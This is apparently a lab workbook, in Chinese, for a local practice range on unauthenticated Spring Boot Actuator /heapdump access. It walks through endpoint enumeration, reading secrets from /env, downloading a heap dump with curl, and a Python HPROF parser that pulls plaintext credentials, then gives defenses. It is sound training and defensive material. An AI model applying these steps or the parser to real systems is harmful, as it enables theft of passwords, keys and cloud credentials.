# Actuator /heapdump 未授权访问练习手册

配套靶场：`~/代码库/靶场/heapdump/`（独立 compose，不并入根编排）

---

## 写在前面

这一关练的是 Spring Boot Actuator 的 `/actuator/heapdump` 未授权访问。
它的危害不是拿 shell，而是**整份内存被打包带走**：数据库密码、JWT 密钥、
云凭证、会话 token 都在里面，而且是明文——哪怕 `/actuator/env` 已经把它们打码成 `******`。

靶场用纯 JDK 8 实现（`com.sun.net.httpserver` + `HotSpotDiagnosticMXBean`），
不拉 Spring 依赖。这么做的原因：

- `dumpHeap()` 是 JDK 自带 MBean，dump 出来的是**真实 HPROF**，和真 Spring Boot 应用的堆格式完全一致
- 省掉 Spring Boot 那堆依赖，构建快，离线也能跑
- 端点路径和 JSON 响应刻意模仿 Actuator 的样子（`/_links`、`propertySources`），练的思路可迁移

这份手册要做完五件事：

- 从端点到堆文件再到字符串，把每一步是谁做的讲清楚（第 1 节）
- 五关递进：端点枚举 → env 明文 → 堆里挖密码 → 堆里挖环境变量凭证 → 修复对照（第 2 节）
- 把 `parse_hprof.py` 逐行拆开，看懂 HPROF 二进制格式（第 3 节）
- 打掉几个常见错误结论，附错误结论原文和实测反证（第 4 节）
- 给防御要点和真实环境的差异说明（第 5、6 节）

**前置**：会 `curl`、看得懂 JSON、知道 HTTP 路径是什么即可。不需要懂 Spring Boot，
也不需要懂 JVM 内部——HPROF 格式在第 3 节从零讲。

文中标注「源码」的是读代码得出的，标注「实测」的是在本机跑出来的，两者不混。
实测环境：macOS arm64 / Docker 29.7.2 / `eclipse-temurin:8-jdk`，2026-11-24。

---

## 0. 三分钟把环境跑起来

```bash
cd ~/代码库/靶场
./heapdump/up.sh
```

`up.sh` 做三件事：构建镜像 → 启动三个 JVM → 轮询端口确认就绪。
本机 buildx 默认会因 `~/.docker/buildx` 不可写报 `operation not permitted`，
脚本已封装三级回退，不用手动配 `BUILDX_CONFIG`。

起来之后：

```
[+] 就绪：
   L1/L2 vuln    http://127.0.0.1:19390/
   L3/L4 hidden  http://127.0.0.1:19391/
   L5   patched  http://127.0.0.1:19392/
```

三个端口是同一个容器里的三个 JVM（`app/start.sh`，源码），区别只在 mode：

- `19390` → `vuln`：actuator 全开，env 里敏感项明文
- `19391` → `hidden`：基础路径改成 `/manage`，env 密码打码，只能靠堆
- `19392` → `patched`：只留 health，heapdump 端点 404

四个 flag 分别在容器的 `/app/flags/l1.flag` ~ `l4.flag`，由 `flags/` 只读挂载进去。
停止用 `./heapdump/down.sh`。

---

## 1. 原理：一个配置错误怎么变成整份内存泄露

### 1.1 端点是怎么暴露的

Spring Boot Actuator 是内置的运维监控组件。它默认只开放 `health` 和 `info`，
但配置写成下面这样，所有端点全开（源码里 `APP_CONFIG` 也有这一项，模拟真实配置）：

```properties
management.endpoints.web.exposure.include=*
```

其中 `/actuator/heapdump` 底层调用的是 `HotSpotDiagnosticMXBean.dumpHeap()`，
把当前 JVM 的整个堆写成一份二进制快照返回给 HTTP 客户端。
这不是什么冷门 0day，是**默认安全、配置错了就不安全**的典型。

真实环境里往往还叠加两个问题：

- 管理端点和业务共用一个端口，公网可达
- 没给 Actuator 挂认证（Spring Security 没配或配错规则）

于是任何人 `GET /actuator/heapdump` 就能把内存打包下载。

### 1.2 为什么 heapdump 能看到 env 看不到的东西

这是理解这一关的关键。`/actuator/env` 确实会脱敏：源码第 60 行，`vuln` 之外的模式
把密码写成 `******`。但脱敏发生在**序列化输出**那一刻——响应 JSON 里是星号，
`APP_CONFIG` 这个 `Map` 对象在堆里存的仍是完整明文。

heapdump 拿的是 JVM 内存的原始快照，不经过 Actuator 的脱敏逻辑。所以：

- `env` 端点：`spring.datasource.password = ******`
- heapdump 里：`Db!2026#flag{heapdump_l2_db_password}`

同理，JWT 密钥（`app.jwt.secret`）、会话 token（`AppInstance.sessionToken`）、
云凭证（`CloudCredentials.secretKey`，从环境变量读入）全部以 `String` 对象常驻堆中。
只要对象还可达，就一定出现在 dump 里。源码第 65~68 行用 static 字段强引用它们，
保证不被 GC 回收。

### 1.3 整条链

```
配置 include=*
  → /actuator 端点清单泄露 heapdump 的存在
  → GET /actuator/heapdump 下载真实 HPROF
  → 解析 HPROF 里的 char[] 记录
  → 明文密码 / 密钥 / 云凭证到手
```

每一步都没有绕过任何安全机制——每一步都是配置允许的。这就是它容易被忽视的原因。

---

## 2. 五关解法

### L1 — 端点枚举（vuln, 19390）

Actuator 的 `/actuator` 本身就是端点清单，访问它会主动列出所有可用端点，包括 heapdump。
真实渗透里这一步用来确认攻击面，不用猜路径。

```bash
curl -s http://127.0.0.1:19390/actuator
```

实测响应（节选）：

```json
{"_links":{"self":{"href":"/actuator"},"health":{"href":"/actuator/health"},
"env":{"href":"/actuator/env"},
"heapdump":{"href":"/actuator/heapdump","templated":false}}}
```

接着看 env：

```bash
curl -s http://127.0.0.1:19390/actuator/env | python3 -m json.tool
```

vuln 模式把 flag 当普通配置项明文返回，直接拿到：

```
flag{heapdump_l1_actuator_enum}
```

### L2 — env 里的密码（vuln, 19390）

同一个 env 响应里，数据库密码和 JWT 密钥都是明文（源码第 58~63 行）：

```
spring.datasource.password = Db!2026#flag{heapdump_l2_db_password}
app.jwt.secret              = HS512-flag{heapdump_l3_jwt_secret}-end
```

L2 flag：`flag{heapdump_l2_db_password}`

L3 的 flag 这里也顺便看到了，但在真实环境里这两个字段通常都会打码——所以下一关才是重点。

### L3/L4 — 从真实堆里挖（hidden, 19391）

hidden 模式把基础路径改成 `/manage`（源码 `BASE = "/manage"`），
env 里的密码变成 `******`。先确认确实看不见明文：

```bash
curl -s http://127.0.0.1:19391/manage/env | python3 -c "
import sys, json
p = json.load(sys.stdin)['propertySources'][0]['properties']
print('password =', p['spring.datasource.password']['value'])
"
```

实测输出：

```
password = ******
```

现在下载堆转储。这是**真实的 HPROF**，约 3.4 MB：

```bash
curl -s -o /tmp/h.hprof http://127.0.0.1:19391/manage/heapdump
head -c 19 /tmp/h.hprof        # 确认文件头：JAVA PROFILE 1.0.2
ls -lh /tmp/h.hprof
```

然后用配套解析器提取字符串：

```bash
python3 ~/代码库/靶场/heapdump/poc/parse_hprof.py /tmp/h.hprof
```

实测输出（节选）：

```
[*] HPROF: JAVA PROFILE 1.0.2  idSize=8  段=1
[*] UTF8 字符串=29299  char[]=6833
[*] 命中 7 条：
    HS512-flag{heapdump_l3_jwt_secret}-end
    flag{heapdump_l3_jwt_secret}
    flag{heapdump_l4_cloud_env}
    flag{heapdump_l4_cloud_env}:session-token
```

- L3 flag：`flag{heapdump_l3_jwt_secret}`（来自 `app.jwt.secret` 配置对象）
- L4 flag：`flag{heapdump_l4_cloud_env}`（来自 `CloudCredentials.secretKey`，
  源码第 66~68 行从容器环境变量 `CLOUD_SECRET_KEY` 读入，env 端点完全不返回它）

### L5 — 修复对照（patched, 19392）

```bash
curl -i http://127.0.0.1:19392/actuator/heapdump
```

返回 `404`，端点根本没暴露。这才是正确配置：只保留 `health`，且管理端点不该公网可达。

---

## 3. 逐行拆解 parse_hprof.py

这个文件 96 行，纯标准库，没有依赖。它解决一个很具体的问题：
**Java 8 的 `String` 内容是 `char[]`，普通文本扫描工具看不到。**

### 3.1 整体结构

```
parse(path)   读文件，按 HPROF 格式遍历记录，返回四类结果
main()        调 parse()，按关键字过滤，打印命中
```

只有两个函数。核心全在 `parse()` 里。

### 3.2 读文件头（第 26~31 行）

```python
data = open(path, "rb").read()
end = data.index(b"\x00")
fmt = data[:end].decode("ascii", "replace")
pos = end + 1
id_size = struct.unpack_from(">I", data, pos)[0]
pos += 12
```

HPROF 文件头是 `JAVA PROFILE 1.0.2\0`（以 null 字节结尾的字符串），
后面跟 `u4` 的 id 长度和 `u8` 的时间戳。

- `end = data.index(b"\x00")` 找 null 的位置，前面就是格式串
- `pos = end + 1` 跳过 null，指向 id 长度字段
- `struct.unpack_from(">I", data, pos)` 按**大端**读 4 字节无符号整数
  （`>` 表示大端，`I` 表示 unsigned int）——本机实测 `id_size=8`
- `pos += 12` 跳过 4 字节 id 长度 + 8 字节时间戳，此时 `pos` 指向第一条记录

### 3.3 遍历顶层记录（第 36~45 行）

```python
while pos + 9 <= len(data):
    tag = data[pos]
    length = struct.unpack_from(">I", data, pos + 5)[0]
    body = data[pos + 9:pos + 9 + length]
    pos += 9 + length
```

每条顶层记录的格式固定：`tag(1字节) + time(4字节) + length(4字节) + body`。
所以 `tag` 在 `pos`，`length` 在 `pos+5`（跳过 tag 和 time），body 从 `pos+9` 开始。
`pos += 9 + length` 把游标推到下一条记录。

循环条件 `pos + 9 <= len(data)` 保证至少还能读出一个完整的记录头，避免越界。

两个关心的 tag：

- `0x01` = `STRING_IN_UTF8`：常量池字符串，类名、字段名等。单字节 UTF-8，
  跳过 `id_size` 字节的 id 后直接解码（第 44~45 行）
- `0x1c` = `HEAP_DUMP_SEGMENT`：**对象都在这里**，是一个很大的 body

### 3.4 在堆段里找 char[]（第 47~68 行）

这是整个脚本最关键的部分。堆段内部不是顶层记录格式，而是一串子记录，
每个子记录以 1 字节类型码开头。我们要找的是 `0x23 PRIMITIVE_ARRAY_DUMP`：

```
0x23 + id(id_size 字节) + serial(4字节) + count(4字节) + type(1字节) + data
```

代码没有完整实现 HPROF 所有子记录的跳转规则（那要写几百行），而是用了一个务实的办法：
在堆段 body 里逐字节扫描 `0x23`（第 51~54 行）：

```python
q = 0
n = len(body)
while q + 1 < n:
    if body[q] != 0x23:
        q += 1
        continue
```

找到候选后计算字段位置（第 55~59 行）：

```python
r = q + 1 + id_size + 4      # 跳 tag + id + serial，r 指向 count
count = struct.unpack_from(">I", body, r)[0]
tc = body[r + 4]              # r+4 是 type 字段
```

然后三个条件过滤（第 60~62 行）：

```python
if tc != 5 or count == 0 or count > 200000:
    q += 1
    continue
```

`type=5` 就是 char。`count=0` 是空数组，`count>200000` 基本是误命中（正常字符串没这么长），
两者都跳过，避免误把随机字节当数组。

最后按 UTF-16BE 解码并推进游标（第 63~68 行）：

```python
raw = body[r + 5:r + 5 + count * 2]
if len(raw) == count * 2:
    chars.append(raw.decode("utf-16-be", "replace"))
    q = r + 5 + count * 2
else:
    q += 1
```

`count * 2` 是因为每字符 2 字节。`decode(..., "replace")` 让非法字节变成替代符号，
不会因为个别脏数据抛异常中断整个扫描。

### 3.5 过滤输出（第 84~92 行）

```python
hits = set()
for s in utf8s + chars:
    if kw in s:
        for m in re.findall(r"flag\{[^}]*\}", s):
            hits.add(m)
        hits.add(s[:200])
```

- `set()` 去重：同一个字符串在堆里可能有多个引用，dump 出来会重复
- 先用关键字 `kw`（默认 `flag{`）粗筛
- 再用正则 `flag\{[^}]*\}` 把 flag 从整段配置里抠出来，比如从
  `Db!2026#flag{heapdump_l2_db_password}` 里只取 flag 部分
- 同时保留整段的前 200 字符，方便看到上下文（密码前缀、密钥前缀）

这套逻辑对真实堆文件同样有效：把关键字换成 `password`、`AKIA`、`BEGIN RSA`
就能挖不同类型的敏感数据。

---

## 4. 认知纠错：四个错误结论与实测反证

这一节记录搭建和解题过程中实际走过的弯路。错误结论原文照录，再用实测数据打掉。

### 错误 1：「dump 文件有了，`strings | grep flag` 就能出结果」

**错误结论原文**：「heapdump 下载下来了，`strings heapdump.hprof | grep flag` 直接搜不就行了，
写什么解析器。」

**实测反证**：

```
$ strings heapdump-vuln.hprof | grep -oE 'flag\{[^}]*\}' | sort -u
（无输出）
```

用 Python 直接搜字节确认 flag 确实在文件里，只是编码不对：

```
utf-16-be first offset 2104604 count 7
utf-16-le first offset 2104605 count 7
utf-8     first offset -1       count 0
```

**修正**：Java 8 的 `String.value` 是 `char[]`，每字符 2 字节 UTF-16。
`strings` 按单字节 ASCII 扫，看到的是 `f\x00l\x00a\x00g`，匹配不上 `flag`。
macOS 自带的 `strings` 还不支持 GNU 的 `-el` 选项：

```
$ strings -el heapdump.hprof
error: /Library/Developer/CommandLineTools/usr/bin/strings: unknown flag: -el
```

必须按 HPROF 格式解析 `char[]` 记录，再用 UTF-16BE 解码。这就是 `parse_hprof.py` 的由来。

### 错误 2：「PRIMITIVE_ARRAY_DUMP 的 char 类型码是 2」

**错误结论原文**：「查到 HPROF 里 primitive array 的 type 2 是 char，
判断 `type_code == 2` 应该就能把字符串抓出来。」

**实测反证**（第一版解析器输出）：

```
[*] 解析到 STRING_IN_UTF8=29299  char[]=0
[*] 命中 0 条：
```

`char[]=0` 说明过滤器把所有记录都排除了。查 HPROF 规范后确认类型码：

- `2` = object
- `4` = boolean
- `5` = char
- `6` = float
- `7` = double
- `8` = byte
- `9` = short
- `10` = int
- `11` = long

**修正**：把判断改成 `type_code == 5`。

### 错误 3：「对象记录在顶层 tag 0x08 里」

**错误结论原文**：「HPROF 的 PRIMITIVE_ARRAY_DUMP 是 tag 0x08，
直接在顶层记录流里找这个 tag 就行。」

**实测反证**——统计顶层所有 tag 的分布：

```
id_size 8 records 31147
0x1  29299     ← STRING_IN_UTF8
0x1c 1         ← HEAP_DUMP_SEGMENT（只有一个，但 body 有 2250142 字节）
0x2  1790      ← LOAD_CLASS
0x2c 1         ← HEAP_DUMP_END
0x4  49        ← STACK_FRAME
0x5  7         ← STACK_TRACE
```

根本没有 `0x08`。所有对象数据都被塞在那唯一一个 `0x1c` 段的 body 里，
子记录的 tag 是 `0x23`，跟顶层记录的 tag 空间不是一回事。

**修正**：先定位顶层 `0x1c`，再在它的 body 内部找 `0x23`。这就是第 3.4 节双层循环的原因。

### 错误 4：「createTempFile 创建的路径可以直接给 dumpHeap 用」

**错误结论原文**：「`File.createTempFile()` 返回一个临时路径，传给 `dumpHeap()` 让它写就行。」

**实测反证**——下载堆转储时 HTTP 返回 500：

```
$ cat /tmp/heapdump-vuln.hprof
{"status":500,"error":"java.io.IOException: File exists"}
```

`HotSpotDiagnosticMXBean.dumpHeap()` 要求目标文件**不存在**，而 `createTempFile()`
已经把文件建好了。

**修正**（源码第 147~149 行）：

```java
File f = File.createTempFile("heapdump-", ".hprof");
// dumpHeap 要求目标路径不存在，createTempFile 会先建文件，这里必须先删掉
f.delete();
```

删掉空文件后再 dump。dump 完读成字节数组返回，最后再 `f.delete()` 清理。

### 小结

这四个错误的共同点：**都是把「听起来对的模型」当成了事实**。
`strings` 默认按 ASCII、HPROF 的类型码、记录的嵌套层级、`dumpHeap` 的文件存在性要求——
每一条都能靠一次实测推翻。所以这一关的做题方法不是猜，而是先看文件头、统计 tag 分布、
再决定怎么解析。

---

## 5. 防御要点

- `management.endpoints.web.exposure.include` 明确列白名单（如 `health,info`），绝不用 `*`，
  也不要用 `*,!heapdump` 这种依赖排除列表的写法——新端点上线时容易漏
- Actuator 走独立管理端口，只绑内网地址，不要和业务端口共用、更不要直接暴露公网
- 给管理端点挂认证和授权（Spring Security），别只靠网络位置做隔离
- 敏感配置走配置中心或 KMS，运行时不要在堆里长期留存明文 `String`——这是治本，但改造成本高
- 出口侧可以做兜底：WAF / 网关拦截 `/actuator/**` 路径，尤其是 `.hprof` 响应

一句话：**端点收敛 + 网络隔离 + 认证**三件事缺一不可。只做其中一件，仍有别的路径能到。

---

## 6. 靶场与真实环境的差异

说清楚哪些是简化，避免把靶场结论直接套到真实项目上：

- **服务端不是 Spring Boot**。用 JDK 自带 `HttpServer` 模拟了 Actuator 的路径和 JSON 格式，
  没有 Spring 的依赖注入、安全链、端点自动装配。但 `dumpHeap()` 是同一个 JDK MBean，
  dump 出的 HPROF 格式与真应用完全一致
- **flag 是训练数据**。四个 flag 从文件读入，放在 static 字段或实例对象里，
  刻意保证常驻堆。真实应用里敏感数据可能在请求结束后就被 GC，是否还在堆里要看时机
- **堆大小不同**。靶场 JVM 用 `-Xmx256m`，dump 约 3.4 MB；真实 Spring Boot 应用
  动辄几百 MB 甚至上 GB，解析脚本还能跑，但会慢很多，建议给 Python 足够的内存
- **JDK 版本差异**。靶场是 Java 8，`String.value` 是 `char[]`（UTF-16）。
  Java 9+ 改成 `byte[]` + compact strings，纯 ASCII 字符串会以单字节存储，
  这时 `strings` 有可能直接扫到——解析器的 char[] 分支扫不到，但 UTF8 常量分支仍有效。
  真实目标要先看堆里的编码再选工具
- **没有认证层**。靶场三个模式都没做 Spring Security，专注练「端点暴露 → 堆解析」这条链。
  真实环境可能要先用别的漏洞绕过认证才能到 heapdump

---

## 7. 自检清单

打完这一轮，确认自己能回答：

- `/actuator` 端点清单为什么本身就是信息泄露？
- env 的 `******` 和 heapdump 里的明文，差在哪一步？
- HPROF 的顶层记录和堆段子记录分别是什么格式？为什么是两层？
- Java 8 的 `String` 在 `char[]` 里怎么编码？为什么 `strings` 扫不到？
- `parse_hprof.py` 第 55 行 `r = q + 1 + id_size + 4` 这四个偏移量分别跳过什么？
- 修复要同时做哪三件事，只做一件为什么不够？

能答上来，这一关就过关了。
